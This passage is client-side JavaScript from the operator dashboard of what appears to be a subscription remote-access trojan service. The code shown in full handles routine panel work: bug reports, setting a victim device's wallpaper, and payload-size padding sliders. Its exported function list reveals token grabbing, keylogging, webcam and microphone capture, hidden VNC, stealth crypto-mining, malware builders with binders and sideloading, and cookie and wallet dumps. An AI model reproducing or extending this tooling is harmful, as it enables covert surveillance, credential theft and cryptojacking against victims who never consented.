    const data = await r.json().catch(() => ({}));
    if (r.ok && data.success) {
      if (titleEl) titleEl.value = '';
      if (descEl) descEl.value = '';
      if (st) { st.textContent = '✅ Bug report submitted! Support will review it shortly.'; st.style.color = '#22c55e'; setTimeout(() => st.textContent = '', 4000); }
      loadMyBugs();
    } else {
      if (st) { st.textContent = '❌ ' + (data.error || 'Failed to submit bug report.'); st.style.color = '#ef4444'; }
    }
  }

  async function loadMyBugs() {
    const token = localStorage.getItem('cc_auth_token') || '';
    if (!token) return;
    try {
      const list = await fetch('/api/bugs', { headers: { 'Authorization': 'Bearer ' + token } }).then(r => r.json());
      _myBugs = Array.isArray(list) ? list : [];
      renderMyBugs();
    } catch(e) {}
  }

  function renderMyBugs() {
    const listEl = document.getElementById('my-bugs-list');
    if (!listEl) return;
    if (!_myBugs.length) {
      listEl.innerHTML = '<div style="color:#8b929e;font-size:12px;text-align:center;padding:12px">No bugs reported yet.</div>';
      return;
    }
    listEl.innerHTML = _myBugs.map(b => `
      <div style="background:#141722;border:1px solid #1e2030;border-radius:8px;padding:12px;font-size:13px">
        <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:4px">
          <strong style="color:#fff">${escHtml(b.title)}</strong>
          <span style="font-size:11px;color:#8b929e">${new Date(b.created_at).toLocaleDateString()}</span>
        </div>
        <div style="color:#8b929e;font-size:12px;margin-bottom:8px">${escHtml(b.description)}</div>
        ${b.admin_reply ? `
          <div style="background:rgba(34,197,94,0.1);border:1px solid rgba(34,197,94,0.25);border-radius:6px;padding:8px 10px;margin-top:6px">
            <div style="font-size:11px;font-weight:700;color:#22c55e;margin-bottom:2px">👑 Support Reply:</div>
            <div style="color:#e8eaf0;font-size:12.5px">${escHtml(b.admin_reply)}</div>
          </div>
        ` : '<span style="font-size:11px;color:#fbbf24">⏳ Pending review by team</span>'}
      </div>
    `).join('');
  }

  function handleBugReply(bug) {
    const dot = document.getElementById('cc-bug-unread-dot');
    if (dot) dot.style.display = 'inline-block';
    loadMyBugs();
  }

  function handleBugClosed(bugId) {
    loadMyBugs();
  }

  // ── Wallpaper Control (1-Click Upload) ──────────────────────────────────
  function triggerWallpaperUpload() {
    if (!activeDeviceId) return;
    const input = document.getElementById('direct-wallpaper-input');
    if (input) {
      input.value = '';
      input.click();
    }
  }

  function onDirectWallpaperSelected(input) {
    if (!input.files || !input.files[0] || !activeDeviceId) return;
    const file = input.files[0];
    const st = document.getElementById('wallpaper-status');
    if (st) {
      st.textContent = `⏳ Reading "${file.name}" and updating device wallpaper…`;
      st.style.color = '#fbbf24';
    }

    const reader = new FileReader();
    reader.onload = (e) => {
      const b64 = e.target.result.split(',')[1];
      if (st) {
        st.textContent = `⏳ Sending "${file.name}" to device…`;
        st.style.color = '#38bdf8';
      }
      send({
        type: 'set_wallpaper',
        deviceId: activeDeviceId,
        data: b64,
        url: null
      });
    };
    reader.readAsDataURL(file);
  }

  function handleSetWallpaperResult(msg) {
    const st = document.getElementById('wallpaper-status');
    if (msg.success) {
      if (st) {
        st.textContent = '✅ Wallpaper successfully updated on device desktop!';
        st.style.color = '#22c55e';
      }
    } else {
      if (st) {
        st.textContent = `❌ Failed to set wallpaper: ${msg.error || 'Unknown error'}`;
        st.style.color = '#ef4444';
      }
    }
  }

  // Check announcement, bugs, and load existing chat on init
  setTimeout(() => {
    if (location.protocol === 'file:') return;
    loadExistingChat();
    checkLatestAnnouncement();
    loadMyBugs();
  }, 1000);

  // Enter key for chat
  document.addEventListener('DOMContentLoaded', () => {
    const inp = document.getElementById('cc-chat-input');
    if (inp) inp.addEventListener('keydown', e => { if (e.key === 'Enter') sendChatMsg(); });
    const ri = document.getElementById('redeem-key-input');
    if (ri)  ri.addEventListener('keydown', e => { if (e.key === 'Enter') redeemKey(); });
  });

  function abUpdatePufferVal(val) {
    _abTargetSize = parseInt(val, 10) || 75;
    try { localStorage.setItem('cc_ab_target_size', String(_abTargetSize)); } catch(e) {}
    var valEl = document.getElementById('ab-puffer-val');
    if (valEl) valEl.textContent = _abTargetSize + ' MB';
    var chk = document.getElementById('ab-enable-puffer');
    if (chk && !chk.checked) chk.checked = true;
    abTogglePufferSlider();
  }

  function abTogglePufferSlider() {
    var chk = document.getElementById('ab-enable-puffer');
    var row = document.getElementById('ab-puffer-row');
    if (row) {
      if (chk && chk.checked) {
        row.style.opacity = '1';
      } else {
        row.style.opacity = '0.5';
      }
    }
  }

  function abJarUpdatePufferVal(val) {
    var n = Math.max(1, Math.min(10, parseInt(val, 10) || 5));
    try { localStorage.setItem('cc_ab_jar_puffer_size', String(n)); } catch(e) {}
    var input = document.getElementById('ab-jar-puffer-size');
    if (input && String(input.value) !== String(n)) input.value = String(n);
    var valEl = document.getElementById('ab-jar-puffer-val');
    if (valEl) valEl.textContent = n + ' MB';
    var chk = document.getElementById('ab-jar-enable-puffer');
    if (chk && !chk.checked) chk.checked = true;
    abJarTogglePufferSlider();
  }

  function abJarTogglePufferSlider() {
    var chk = document.getElementById('ab-jar-enable-puffer');
    var row = document.getElementById('ab-jar-puffer-row');
    if (row) row.style.opacity = (chk && chk.checked) ? '1' : '0.5';
  }

  // ── Features comparison (Free vs Pro) ────────────────────────────────────────
  function syncFeatureComparisonUI() {
    var table = document.getElementById('features-compare-table');
    var btn = document.getElementById('features-toggle-btn');
    var note = document.getElementById('feature-count-note');
    if (!table) return;
    var expanded = !table.classList.contains('is-collapsed');
    var total = parseInt(table.dataset.totalFeatures || '0', 10) || 0;
    var core = parseInt(table.dataset.coreFeatures || '0', 10) || 0;
    if (btn) {
      btn.setAttribute('aria-expanded', expanded ? 'true' : 'false');
      btn.textContent = expanded ? 'Show fewer features' : ('Show all features (+' + Math.max(0, total - core) + ')');
    }
    if (note) {
      note.textContent = expanded ? ('Showing all ' + total + ' features') : ('Showing ' + core + ' main features of ' + total);
    }
  }

  function initFeatureComparison() {
    var table = document.getElementById('features-compare-table');
    if (!table) return;
    var allRows = table.querySelectorAll('tbody tr.feature-row');
    var coreRows = table.querySelectorAll('tbody tr.feature-row:not(.feature-extra)');
    table.dataset.totalFeatures = String(allRows.length);
    table.dataset.coreFeatures = String(coreRows.length);
    table.classList.add('is-collapsed');
    syncFeatureComparisonUI();
  }

  function toggleAllFeatures() {
    var table = document.getElementById('features-compare-table');
    if (!table) return;
    table.classList.toggle('is-collapsed');
    syncFeatureComparisonUI();
    if (!table.classList.contains('is-collapsed')) {
      var btn = document.getElementById('features-toggle-btn');
      if (btn && btn.scrollIntoView) {
        try { btn.scrollIntoView({ block: 'nearest', behavior: 'smooth' }); } catch (e) {}
      }
    }
  }

  initFeatureComparison();

  return {
    showView, openViewer, closeViewer,
    toggleInput, toggleFullscreen, toggleStartup,
    toggleMonitorMenu, selectMonitor,
    openToolView, closeToolView, toggleNewSessionMenu,
    newSession, closeSession, switchSession, clearTerminal,
    navigateUp, refreshFiles, downloadFile, fsNavigateTo,
    handleUploadSelection, cancelUpload, confirmUpload,
    sendShutdown, sendRestart, sendSelfDestruct,
    refreshDevices, closeConfirm, deleteDevice,
    refreshProcesses, filterProcesses,
    startWebcam, stopWebcam,
    startMic, stopMic, toggleAudioListen,
    refreshSysInfo,
    openChat, closeChat, sendChatMessage,
    grabTokens,
    startKeylogger, stopKeylogger, clearKeylogger, klSwitchTab, klFilter,
    playAudio, uploadAndPlayAudio, stopAudio, showMsgBox,
    triggerJumpscare, jumpscareDurationChange,
    screenFxRotate, screenFxInvert, monitorPower, volumeSet, volumeMute, volumeChaos, volumeChaosStop, blockInput, unblockInput,
    ttsSpeak, ttsPreset,
    startRdp, stopRdp, rdpSendKey, rdpSendType,
    startHvnc, stopHvnc, hvncSendKey, hvncSendType, hvncLaunch, hvncLaunchCustom,
    toggleMinerCard, minerStart, minerStop, minerSetPower, minerSetStealth,
    dvMinerStart, dvMinerStop, dvMinerPower, dvMinerSetStealth,
    buildMinerExe, openDvMinerTool,
    saveGlobalWallet, saveGlobalPool,
    globalSetPower, globalSetStealth,
    globalStartAll, globalStopAll, globalStealthAll,
    builderSetPower,
    fetchEarnings,
    deleteKnownMiner,
    blockerRefresh, blockerToggle, blockerToggleCustom, blockerUnblockCustom, blockerClearAll,
    openUrl, openUrlPreset,
    triggerWallpaperUpload, onDirectWallpaperSelected,
    abPresetChange, abIconChange, abUpdatePreview, abBuild, abDownload,
    abSideloadChange, abBuildBinder, abDownloadBinder,
    abBuildJar, abDownloadJar, switchBuilderTab, abTogglePufferSlider, abUpdatePufferVal,
    abJarTogglePufferSlider, abJarUpdatePufferVal,
    abJarSideloadChange, abJarSideloadClear,
    ckCopyDump, ckDownloadDump, downloadWalletFile,
    extraWebhookInputChanged, extraCheckWebhooks, extraStartSpam, extraStopSpam, extraClearLog,
    toggleAllFeatures, initFeatureComparison,
    statsSetRange, statsRefresh,
    navUp: navigateUp,
    // Offline Browser (PRO)
    openOfflineBrowser, closeOfflineBrowser, offlineSwitchTab, offlineCopy, offlineRetry,
    // Auth, announcement, bugs & upgrade
    logout, showUpgradeModal, closeUpgradeModal, redeemKey, openSupportChat,
    toggleChat, sendChatMsg, showProRequired, showComingSoonModal,
    dismissAnnouncement,
    // Bug Reports
    showBugModal, closeBugModal, submitBugReport, loadMyBugs,
    // Settings & Password Management
    changePassword,
    resetAgentToken,
    refreshNotifyWebhook, saveNotifyWebhook, clearNotifyWebhook,
    removeMiner, dvMinerRemove,
    clearAllGhostDevices,
  };
})();

// Direct window attachments
window.App = App;
window.showBugModal = App.showBugModal;
window.closeBugModal = App.closeBugModal;
window.submitBugReport = App.submitBugReport;
window.changePassword = App.changePassword;
window.resetAgentToken = App.resetAgentToken;
window.abSideloadChange = App.abSideloadChange;
window.abBuildBinder = App.abBuildBinder;
window.abDownloadBinder = App.abDownloadBinder;
window.handleUploadSelection = App.handleUploadSelection;
window.abTogglePufferSlider = App.abTogglePufferSlider;
window.abUpdatePufferVal = App.abUpdatePufferVal;

